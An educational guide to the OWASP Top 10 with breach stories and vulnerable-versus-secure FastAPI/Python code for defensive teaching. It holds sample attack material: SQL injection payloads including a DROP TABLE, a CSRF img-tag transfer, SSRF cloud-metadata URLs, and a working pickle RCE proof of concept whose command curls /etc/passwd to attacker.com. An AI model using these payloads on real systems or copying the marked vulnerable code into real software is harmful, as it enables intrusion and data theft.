# 🟢 Easy — OWASP Top 10 Explained

The OWASP Top 10 is the industry standard for "what attackers will try first." Every vulnerability listed here has been exploited in real production systems — often by automated scanners, sometimes by nation-state actors, sometimes by bored teenagers with a Kali Linux VM.

This document walks you through all ten with plain-English explanations, real breach stories, detection strategies, and concrete FastAPI/Python fixes.

---

## 1. SQL Injection (SQLi)

### What Is It?

SQL Injection occurs when user-supplied input is concatenated directly into a SQL query string. The database cannot distinguish between the intended SQL structure and the injected payload, so it executes the attacker's commands.

### Real Breach: Sony PlayStation Network (2011)

Attackers exploited SQL injection on the PlayStation Network login endpoint. Result: **77 million accounts compromised** — usernames, passwords (stored in plaintext), credit card data, addresses. Sony's network was offline for 23 days. Estimated damages: **$171 million**.

The vulnerability was found in a login form — one of the simplest targets imaginable.

### How to Detect It

- Code review: search for f-strings, `.format()`, or `+` used to build SQL strings
- Automated: tools like `sqlmap` can detect it in minutes
- Manual: try `' OR '1'='1` in any text field — if it changes the response, you're vulnerable

### Vulnerable Code

```python
from fastapi import FastAPI, Query
import psycopg2

app = FastAPI()

# ❌ VULNERABLE — never do this
@app.get("/users/search")
def search_users(username: str = Query(...)):
    conn = psycopg2.connect("dbname=mydb user=postgres")
    cursor = conn.cursor()
    
    # DANGER: user input is directly interpolated into SQL
    query = f"SELECT id, email FROM users WHERE username = '{username}'"
    cursor.execute(query)
    
    return cursor.fetchall()
```

**Attack payload:** `GET /users/search?username=' OR '1'='1` 

This produces: `SELECT id, email FROM users WHERE username = '' OR '1'='1'`

Which returns **every user in the database**.

Worse payload: `'; DROP TABLE users; --` which deletes your entire users table.

### Secure Fix

```python
from fastapi import FastAPI, Query
from sqlalchemy import text
from sqlalchemy.orm import Session
from app.database import get_db
from fastapi import Depends
from typing import List

app = FastAPI()

# ✅ SECURE — parameterized query with SQLAlchemy
@app.get("/users/search")
def search_users(
    username: str = Query(..., min_length=1, max_length=100),
    db: Session = Depends(get_db)
) -> List[dict]:
    # Parameters are NEVER interpolated into SQL — they are bound separately
    # The database driver handles all escaping
    result = db.execute(
        text("SELECT id, email FROM users WHERE username = :username"),
        {"username": username}
    )
    rows = result.fetchall()
    return [{"id": row.id, "email": row.email} for row in rows]
```

**The rule:** The SQL structure and the data must travel separately. Always.

### SQLAlchemy ORM (even better)

```python
from sqlalchemy.orm import Session
from app.models import User

# ✅ ORM queries are parameterized by default — no raw SQL at all
def get_user_by_username(db: Session, username: str) -> User | None:
    return db.query(User).filter(User.username == username).first()
```

### Prevention Checklist

- [ ] Never use f-strings, `.format()`, or `%s %` to build SQL strings
- [ ] Always use SQLAlchemy ORM or `text()` with bound parameters
- [ ] Use a DB user with minimal permissions (no DROP, no CREATE in app user)
- [ ] Enable a WAF (Web Application Firewall) in production

---

## 2. Cross-Site Scripting (XSS)

### What Is It?

XSS occurs when an attacker injects malicious JavaScript into content that other users will see in their browsers. The browser trusts the HTML it receives from your server and executes the script — stealing cookies, redirecting users, defacing pages, or capturing keystrokes.

**Stored XSS:** The payload is saved to the database and executed every time a user views that content.
**Reflected XSS:** The payload is in the URL/request and reflected back in the response.
**DOM-based XSS:** The payload is processed entirely in the browser's DOM without touching the server.

### Real Breach: Samy Worm, MySpace (2005)

A 19-year-old named Samy Kamkar injected a self-propagating XSS payload into his MySpace profile. Any user who viewed his page had the script automatically added to their own profile and friend request Samy. It spread to **one million profiles in under 20 hours** — the fastest-spreading piece of code in history at the time. This was not even a malicious hack — imagine if it had stolen session cookies.

More recently, a 2018 Ticketmaster breach involving a compromised third-party JavaScript file exposed 40,000 customers' payment details.

### Why the Backend Cares About XSS

You might think XSS is purely a frontend problem — and it's true that frontend frameworks like React auto-escape by default. But the **backend is responsible for**:

1. Not storing raw HTML payloads in the database
2. Not reflecting unsanitized user input in API responses that are rendered as HTML
3. Setting the correct `Content-Security-Policy` headers (covered in intermediate)

### Vulnerable Code

```python
from fastapi import FastAPI
from fastapi.responses import HTMLResponse

app = FastAPI()

# ❌ VULNERABLE — reflects user input directly into HTML
@app.get("/greet", response_class=HTMLResponse)
def greet(name: str) -> str:
    # If name = '<script>document.cookie</script>' this executes in the browser
    return f"<html><body><h1>Hello, {name}!</h1></body></html>"
```

### Secure Fix

```python
from fastapi import FastAPI
from fastapi.responses import HTMLResponse
import html

app = FastAPI()

# ✅ SECURE — HTML-escape all user input before rendering
@app.get("/greet", response_class=HTMLResponse)
def greet(name: str) -> str:
    safe_name = html.escape(name)  # Converts < > & " ' to HTML entities
    return f"<html><body><h1>Hello, {safe_name}!</h1></body></html>"
```

For endpoints that must accept and store rich HTML (blog posts, comments with formatting):

```python
import bleach  # pip install bleach

ALLOWED_TAGS = ["p", "b", "i", "em", "strong", "a", "ul", "li", "br"]
ALLOWED_ATTRIBUTES = {"a": ["href", "title"]}

# ✅ Sanitize HTML — allow safe tags, strip everything else
def sanitize_html(raw_html: str) -> str:
    return bleach.clean(
        raw_html,
        tags=ALLOWED_TAGS,
        attributes=ALLOWED_ATTRIBUTES,
        strip=True  # Remove disallowed tags entirely (don't just escape them)
    )

@app.post("/posts")
def create_post(content: str) -> dict:
    safe_content = sanitize_html(content)
    # store safe_content in DB, not the raw content
    return {"stored": safe_content}
```

---

## 3. Cross-Site Request Forgery (CSRF)

### What Is It?

CSRF tricks an authenticated user's browser into making a request to your API that the user did not intend to make. Because the browser automatically includes cookies with every request to a domain, if a victim is logged into your app and visits a malicious site, that site can silently submit forms or trigger API calls on the victim's behalf.

### Real Breach: ING Direct / Netflix (2008)

A security researcher demonstrated CSRF against ING Direct (now Capital One 360), allowing unauthorized money transfers from victim accounts. Netflix was vulnerable to a CSRF attack that allowed changing the user's email address and mailing address — effectively full account takeover.

### How CSRF Attacks Work

```
1. Victim is logged into bank.com (cookie: session=abc123)
2. Victim visits evil.com
3. evil.com contains: <img src="https://bank.com/transfer?to=attacker&amount=1000">
4. Browser auto-sends GET /transfer with the bank.com session cookie
5. Bank.com processes the transfer — victim's money is gone
```

### Secure Fix

**Option 1: SameSite Cookie Attribute**

```python
from fastapi import FastAPI, Response

app = FastAPI()

@app.post("/auth/login")
def login(response: Response) -> dict:
    # SameSite=Strict — cookie NEVER sent on cross-site requests
    # SameSite=Lax — cookie only sent on top-level navigations (safe for most apps)
    response.set_cookie(
        key="session_token",
        value="generated_token_here",
        httponly=True,       # JavaScript cannot read this cookie
        secure=True,         # Only sent over HTTPS
        samesite="strict",   # Never sent on cross-origin requests
        max_age=3600
    )
    return {"message": "Logged in"}
```

**Option 2: Use Authorization Headers (preferred for SPAs and mobile)**

```python
# ✅ JWT in Authorization header — NOT in cookies
# Browsers do not auto-send headers on cross-origin requests
# So CSRF is not possible when using Bearer tokens in headers

from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials
from fastapi import Depends

security = HTTPBearer()

@app.get("/protected")
def protected_route(
    credentials: HTTPAuthorizationCredentials = Depends(security)
) -> dict:
    token = credentials.credentials
    # validate token...
    return {"message": "Access granted"}
```

**Option 3: CSRF Token (for cookie-based auth)**

```python
import secrets
from fastapi import Cookie, Header, HTTPException

def generate_csrf_token() -> str:
    return secrets.token_urlsafe(32)

def verify_csrf_token(
    csrf_cookie: str = Cookie(None),
    x_csrf_token: str = Header(None)
) -> None:
    if not csrf_cookie or not x_csrf_token:
        raise HTTPException(status_code=403, detail="CSRF token missing")
    if not secrets.compare_digest(csrf_cookie, x_csrf_token):
        raise HTTPException(status_code=403, detail="CSRF token invalid")

# Client must:
# 1. Read CSRF token from cookie (JavaScript-accessible)
# 2. Echo it back in X-CSRF-Token header
# 3. Attacker cannot read cookies from another origin — so they can't forge the header
```

---

## 4. Broken Authentication

### What Is It?

Broken authentication covers a range of flaws: weak passwords, no rate limiting on login, predictable session tokens, tokens that never expire, passwords stored in plaintext or with weak hashing, and missing multi-factor authentication.

### Real Breach: LinkedIn (2012 & 2016)

In 2012, LinkedIn suffered a breach exposing 6.5 million password hashes — but the hashes used **unsalted SHA-1**, one of the weakest possible algorithms. By 2016, the full dataset turned out to be **117 million accounts**. Because the hashes were unsalted, attackers cracked the vast majority within days using rainbow tables and GPU brute force.

The fix (bcrypt with a salt) was known for decades. This breach was entirely avoidable.

### Vulnerable Code

```python
import hashlib  # ❌ DO NOT USE FOR PASSWORDS

# ❌ VULNERABLE — MD5/SHA1/SHA256 are NOT password hashing algorithms
def hash_password_wrong(password: str) -> str:
    return hashlib.md5(password.encode()).hexdigest()

# ❌ VULNERABLE — no rate limiting, no account lockout
@app.post("/auth/login")
def login_vulnerable(email: str, password: str, db: Session = Depends(get_db)):
    user = db.query(User).filter(User.email == email).first()
    if not user:
        raise HTTPException(status_code=401, detail="Invalid credentials")
    
    stored_hash = hashlib.md5(password.encode()).hexdigest()
    if user.password_hash != stored_hash:
        raise HTTPException(status_code=401, detail="Invalid credentials")
    
    return {"token": "static_token_12345"}  # ❌ Predictable, never expires
```

### Secure Fix

```python
from passlib.context import CryptContext
from fastapi import HTTPException
import jwt
import secrets
from datetime import datetime, timedelta, timezone

# ✅ bcrypt is the correct algorithm for passwords
pwd_context = CryptContext(schemes=["bcrypt"], deprecated="auto")

def hash_password(password: str) -> str:
    return pwd_context.hash(password)

def verify_password(plain: str, hashed: str) -> bool:
    return pwd_context.verify(plain, hashed)

# ✅ Proper JWT with expiration
SECRET_KEY = secrets.token_urlsafe(32)  # From env in production

def create_access_token(subject: str, expires_minutes: int = 30) -> str:
    expire = datetime.now(timezone.utc) + timedelta(minutes=expires_minutes)
    payload = {"sub": subject, "exp": expire, "jti": secrets.token_urlsafe(16)}
    return jwt.encode(payload, SECRET_KEY, algorithm="HS256")

# ✅ Rate-limited login (see 02-intermediate.md for full slowapi setup)
from slowapi import Limiter
from slowapi.util import get_remote_address

limiter = Limiter(key_func=get_remote_address)

@app.post("/auth/login")
@limiter.limit("5/minute")  # Max 5 attempts per minute per IP
def login_secure(request: Request, credentials: LoginRequest, db: Session = Depends(get_db)):
    user = db.query(User).filter(User.email == credentials.email).first()
    
    # ✅ Always run verify_password even if user not found — prevents timing attacks
    dummy_hash = "$2b$12$notavalidhashbutconstanttime12345678"
    password_ok = verify_password(credentials.password, user.password_hash if user else dummy_hash)
    
    if not user or not password_ok:
        raise HTTPException(status_code=401, detail="Invalid credentials")
    
    return {"access_token": create_access_token(str(user.id)), "token_type": "bearer"}
```

---

## 5. Broken Access Control

### What Is It?

Broken Access Control means users can access resources or perform actions they should not be permitted to. The most common pattern is **IDOR — Insecure Direct Object Reference** — where an API exposes resource IDs directly and does not verify the requesting user owns that resource.

### Real Breach: Facebook (2018)

Facebook's "View As" feature had a broken access control bug that allowed generating an access token for another user. Combined with other bugs, this led to **50 million accounts compromised**. The root cause was an access control check that was applied in some places but not others — a classic IDOR pattern.

### Vulnerable IDOR Example

```python
# ❌ VULNERABLE — anyone can fetch any user's private messages
@app.get("/messages/{message_id}")
def get_message(message_id: int, db: Session = Depends(get_db)):
    message = db.query(Message).filter(Message.id == message_id).first()
    if not message:
        raise HTTPException(status_code=404)
    return message  # Returns message regardless of who owns it!
```

An attacker simply iterates: GET /messages/1, /messages/2, /messages/3...

### Secure Fix

```python
from fastapi import Depends, HTTPException
from app.auth import get_current_user
from app.models import Message, User
from sqlalchemy.orm import Session

# ✅ SECURE — verify ownership before returning data
@app.get("/messages/{message_id}")
def get_message(
    message_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user)  # Must be authenticated
) -> dict:
    message = db.query(Message).filter(
        Message.id == message_id,
        Message.owner_id == current_user.id  # ← ALWAYS filter by owner
    ).first()
    
    if not message:
        # Return 404 (not 403) — don't reveal that the resource exists
        raise HTTPException(status_code=404, detail="Message not found")
    
    return {"id": message.id, "content": message.content}


# ✅ Role-based access control
from enum import Enum

class Role(str, Enum):
    admin = "admin"
    editor = "editor"
    viewer = "viewer"

def require_role(*roles: Role):
    def dependency(current_user: User = Depends(get_current_user)):
        if current_user.role not in roles:
            raise HTTPException(
                status_code=403,
                detail="Insufficient permissions"
            )
        return current_user
    return dependency

@app.delete("/users/{user_id}")
def delete_user(
    user_id: int,
    db: Session = Depends(get_db),
    _: User = Depends(require_role(Role.admin))  # Only admins can delete
) -> dict:
    user = db.query(User).filter(User.id == user_id).first()
    if not user:
        raise HTTPException(status_code=404)
    db.delete(user)
    db.commit()
    return {"deleted": user_id}
```

---

## 6. Security Misconfiguration

### What Is It?

Security Misconfiguration covers everything from leaving debug mode on in production, using default credentials, exposing detailed error messages, leaving cloud storage buckets public, and not disabling unnecessary features.

### Real Breach: Capital One (2019)

Capital One's breach was caused partly by a misconfigured AWS WAF and an over-privileged IAM role. An SSRF vulnerability (see #8 below) allowed querying the AWS metadata endpoint, which returned credentials for a role with read access to 100+ S3 buckets. The root cause: **overly permissive cloud configuration**.

### Vulnerable Code

```python
# ❌ VULNERABLE — debug=True in production exposes stack traces
# Stack traces reveal: file paths, library versions, variable contents, internal logic
app = FastAPI(debug=True)

# ❌ VULNERABLE — generic exception handler returns full traceback
@app.exception_handler(Exception)
async def generic_exception_handler(request, exc):
    import traceback
    return JSONResponse(
        status_code=500,
        content={"error": str(exc), "traceback": traceback.format_exc()}
    )
```

### Secure Fix

```python
import os
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse
import logging

logger = logging.getLogger(__name__)

# ✅ Debug mode controlled by environment variable, defaults to False
app = FastAPI(
    debug=os.getenv("DEBUG", "false").lower() == "true",
    # In production, also disable the docs endpoints:
    docs_url="/docs" if os.getenv("ENVIRONMENT") == "development" else None,
    redoc_url="/redoc" if os.getenv("ENVIRONMENT") == "development" else None,
    openapi_url="/openapi.json" if os.getenv("ENVIRONMENT") == "development" else None,
)

# ✅ Generic error handler — logs internally, returns minimal info to client
@app.exception_handler(Exception)
async def generic_exception_handler(request: Request, exc: Exception) -> JSONResponse:
    logger.error(
        "Unhandled exception on %s %s",
        request.method,
        request.url.path,
        exc_info=True  # Full traceback goes to logs, not to client
    )
    return JSONResponse(
        status_code=500,
        content={"detail": "An internal error occurred"}
        # No stack trace, no exception message exposed to caller
    )
```

```python
# ✅ Use pydantic-settings to enforce required config
from pydantic_settings import BaseSettings

class Settings(BaseSettings):
    DATABASE_URL: str
    SECRET_KEY: str
    ENVIRONMENT: str = "production"
    DEBUG: bool = False
    
    class Config:
        env_file = ".env"
        env_file_encoding = "utf-8"

settings = Settings()  # Will raise ValidationError on startup if required vars are missing
```

---

## 7. Sensitive Data Exposure

### What Is It?

Sensitive Data Exposure occurs when applications inadvertently expose sensitive information such as passwords, credit card numbers, health records, or API keys — through API responses, logs, error messages, or inadequate encryption.

### Real Breach: Adobe (2013)

Adobe's 2013 breach exposed **153 million user records**, including passwords encrypted with 3DES (a block cipher, not a password hashing algorithm) in ECB mode — which means identical passwords produce identical ciphertext, making them trivially crackable. The breach also included password hints stored in plaintext, which revealed the passwords themselves.

### Vulnerable Code

```python
from app.models import User

# ❌ VULNERABLE — returns the hashed password in the API response
@app.get("/users/{user_id}")
def get_user(user_id: int, db: Session = Depends(get_db)) -> dict:
    user = db.query(User).filter(User.id == user_id).first()
    return {
        "id": user.id,
        "email": user.email,
        "password_hash": user.password_hash,  # ❌ NEVER expose this
        "created_at": user.created_at
    }

# ❌ VULNERABLE — logging sensitive data
import logging
logger = logging.getLogger(__name__)

@app.post("/auth/login")
def login(email: str, password: str):
    logger.info(f"Login attempt: email={email}, password={password}")  # ❌ NEVER log passwords
```

### Secure Fix

```python
from pydantic import BaseModel

# ✅ Response model explicitly controls what fields are returned
class UserResponse(BaseModel):
    id: int
    email: str
    username: str
    created_at: str
    # password_hash is NOT in this model — it will never be returned
    
    class Config:
        from_attributes = True

@app.get("/users/{user_id}", response_model=UserResponse)
def get_user(user_id: int, db: Session = Depends(get_db)) -> User:
    user = db.query(User).filter(User.id == user_id).first()
    if not user:
        raise HTTPException(status_code=404)
    return user  # FastAPI will filter to only UserResponse fields

# ✅ Logging without sensitive data
@app.post("/auth/login")
def login(credentials: LoginRequest, db: Session = Depends(get_db)):
    logger.info("Login attempt for email: %s", credentials.email)
    # Never log: credentials.password, JWT tokens, credit card numbers, SSNs
```

---

## 8. Server-Side Request Forgery (SSRF)

### What Is It?

SSRF occurs when your application makes HTTP requests to a URL supplied by the user. An attacker can supply internal URLs — like cloud metadata endpoints, internal services, or localhost — to access resources that should never be reachable from the internet.

### Real Breach: Capital One (2019)

The attacker submitted an SSRF request that caused the server to call `http://169.254.169.254/latest/meta-data/iam/security-credentials/` — AWS's internal metadata endpoint. This returned temporary IAM credentials for the attached role, which had access to 100+ S3 buckets. **100 million customers' data exposed**.

The metadata IP `169.254.169.254` is only reachable from within the cloud VM — but SSRF makes your server fetch it on behalf of the attacker.

### Vulnerable Code

```python
import httpx
from fastapi import FastAPI

app = FastAPI()

# ❌ VULNERABLE — fetches any URL provided by the user
@app.post("/fetch-preview")
async def fetch_preview(url: str) -> dict:
    # Attacker sends: url = "http://169.254.169.254/latest/meta-data/"
    # Or: url = "http://localhost:5432/" (PostgreSQL)
    # Or: url = "http://internal-admin-service/"
    async with httpx.AsyncClient() as client:
        response = await client.get(url)
        return {"content": response.text}
```

### Secure Fix

```python
import httpx
import ipaddress
from urllib.parse import urlparse
from fastapi import HTTPException
import re

ALLOWED_SCHEMES = {"https"}  # Only HTTPS, never HTTP or internal protocols
ALLOWED_DOMAINS_PATTERN = re.compile(r'^[\w.-]+\.(com|org|net|io)$')

def is_safe_url(url: str) -> bool:
    try:
        parsed = urlparse(url)
    except Exception:
        return False
    
    # Only allow HTTPS
    if parsed.scheme not in ALLOWED_SCHEMES:
        return False
    
    hostname = parsed.hostname
    if not hostname:
        return False
    
    # Block localhost variants
    blocked_hosts = {"localhost", "127.0.0.1", "0.0.0.0", "::1"}
    if hostname in blocked_hosts:
        return False
    
    # Block cloud metadata IPs
    try:
        ip = ipaddress.ip_address(hostname)
        if ip.is_private or ip.is_loopback or ip.is_link_local:
            return False
    except ValueError:
        pass  # Not an IP address, continue
    
    # Optionally, allowlist specific domains
    if not ALLOWED_DOMAINS_PATTERN.match(hostname):
        return False
    
    return True

# ✅ SECURE — validate URL before fetching
@app.post("/fetch-preview")
async def fetch_preview(url: str) -> dict:
    if not is_safe_url(url):
        raise HTTPException(status_code=400, detail="Invalid or disallowed URL")
    
    async with httpx.AsyncClient(
        timeout=5.0,          # Short timeout
        follow_redirects=False  # Don't follow redirects — could redirect to internal
    ) as client:
        response = await client.get(url)
        return {"content": response.text[:10000]}  # Limit response size
```

---

## 9. Insecure Deserialization

### What Is It?

Deserialization converts stored/transmitted data back into a Python object. Python's `pickle` module can deserialize arbitrary code — meaning a malicious pickle payload can execute any command on your server.

### Real Breach: Numerous (2020–present)

The Log4Shell vulnerability (CVE-2021-44228) was a Java deserialization/JNDI injection issue in Log4j. Within days of disclosure, over **100 million requests per hour** were probing for it globally. Hundreds of thousands of servers were compromised. Python's `pickle` is the equivalent risk in Python applications.

### Vulnerable Code

```python
import pickle
import base64
from fastapi import FastAPI

app = FastAPI()

# ❌ VULNERABLE — deserializing user-supplied data with pickle
@app.post("/load-session")
def load_session(session_data: str) -> dict:
    # Attacker sends a malicious pickle payload that executes: os.system("rm -rf /")
    decoded = base64.b64decode(session_data)
    session = pickle.loads(decoded)  # ❌ NEVER unpickle user data — RCE risk
    return session
```

**Proof of concept malicious pickle:**

```python
import pickle
import os
import base64

class Exploit(object):
    def __reduce__(self):
        # This executes on the server when unpickled
        return (os.system, ("curl http://attacker.com/steal?data=$(cat /etc/passwd)",))

payload = base64.b64encode(pickle.dumps(Exploit())).decode()
# Send this as session_data — instant Remote Code Execution
```

### Secure Fix

```python
import json
from fastapi import FastAPI, HTTPException
from pydantic import BaseModel
import jwt

app = FastAPI()

# ✅ Use JSON for data exchange — JSON cannot execute code
@app.post("/load-session")
def load_session(session_token: str) -> dict:
    try:
        # ✅ Use signed JWT — tamper-evident, no code execution risk
        payload = jwt.decode(session_token, SECRET_KEY, algorithms=["HS256"])
        return {"user_id": payload["sub"], "role": payload["role"]}
    except jwt.InvalidTokenError as e:
        raise HTTPException(status_code=401, detail="Invalid session")

# ✅ If you must serialize complex objects, use json or msgpack — never pickle
import msgpack  # pip install msgpack
# msgpack is fast binary serialization WITHOUT code execution risk
```

**The rule:** Never use `pickle`, `marshal`, `shelve`, or `yaml.load()` (use `yaml.safe_load()`) on data you did not create yourself.

---

## 10. Using Components with Known Vulnerabilities

### What Is It?

Your application is only as secure as its weakest dependency. Libraries and frameworks accumulate CVEs (Common Vulnerabilities and Exposures) over time. Using an outdated version of a library with a known critical vulnerability is like leaving a door unlocked.

### Real Breach: Equifax (2017)

Equifax was breached because their security team failed to patch **Apache Struts CVE-2017-5638** — a critical vulnerability disclosed in March 2017. The breach was discovered in July 2017 — attackers had four months of access. **147 million Social Security Numbers, birth dates, and addresses** were stolen. Equifax paid **$575 million** to the FTC. The patch had been available for two months before the breach began.

### Detection and Fix

```bash
# ✅ pip-audit — scans your installed packages for known CVEs
pip install pip-audit
pip-audit

# Output example:
# Found 2 known vulnerabilities in 2 packages
# Name          Version  ID             Fix Versions
# cryptography  38.0.0   GHSA-w7pp-m8wf  39.0.1
# Pillow        9.0.0    CVE-2022-22817  9.0.1

# ✅ safety — another CVE scanner
pip install safety
safety check

# ✅ Generate requirements with pinned versions
pip freeze > requirements.txt

# ✅ Keep dependencies updated
pip install pip-tools
pip-compile requirements.in  # Compile pinned requirements from unpinned spec
pip-sync requirements.txt    # Install exactly what's in requirements.txt
```

```python
# ✅ In pyproject.toml — specify version ranges that still get security patches
# [project]
# dependencies = [
#     "fastapi>=0.104.0,<1.0.0",
#     "sqlalchemy>=2.0.0,<3.0.0",
#     "passlib[bcrypt]>=1.7.4",
# ]
```

**Automate it in CI (GitHub Actions):**

```yaml
# .github/workflows/security.yml
name: Security Scan
on: [push, pull_request]
jobs:
  security:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@v5
        with:
          python-version: "3.10"
      - run: pip install pip-audit safety
      - run: pip-audit --requirement requirements.txt
      - run: safety check --full-report
```

---

## Quick Reference: OWASP Top 10

| # | Vulnerability | Root Cause | Primary Fix |
|---|---|---|---|
| 1 | SQL Injection | String concatenation in SQL | Parameterized queries / ORM |
| 2 | XSS | Unsanitized output | html.escape() / bleach / CSP headers |
| 3 | CSRF | Browser auto-sends cookies | SameSite cookies / Bearer tokens |
| 4 | Broken Authentication | Weak passwords/tokens, no rate limiting | bcrypt, JWT, slowapi |
| 5 | Broken Access Control | No ownership checks | Filter by owner_id on every query |
| 6 | Security Misconfiguration | Debug=True, verbose errors in prod | Env-based config, generic error handlers |
| 7 | Sensitive Data Exposure | Logging/returning passwords, hashes | Response models, structured logging |
| 8 | SSRF | Fetching user-supplied URLs | URL allowlisting, block private IPs |
| 9 | Insecure Deserialization | pickle.loads(user_data) | Use JSON or JWT — never pickle user data |
| 10 | Vulnerable Components | Outdated dependencies | pip-audit, safety, automated CI scanning |

---

## Final Checklist: OWASP Top 10

- [ ] All SQL uses parameterized queries or ORM — no f-strings in SQL
- [ ] HTML rendered to users is escaped with html.escape() or sanitized with bleach
- [ ] Auth cookies have SameSite=strict, HttpOnly=True, Secure=True
- [ ] Password hashing uses bcrypt (passlib) — not SHA1, MD5, or SHA256
- [ ] Login endpoint is rate-limited to prevent brute force
- [ ] Every data-fetching query filters by current_user.id (no IDOR)
- [ ] DEBUG=False in production; error handlers return generic messages
- [ ] API response models never include password_hash or sensitive fields
- [ ] No pickle.loads() on user-supplied data
- [ ] pip-audit runs in CI on every pull request
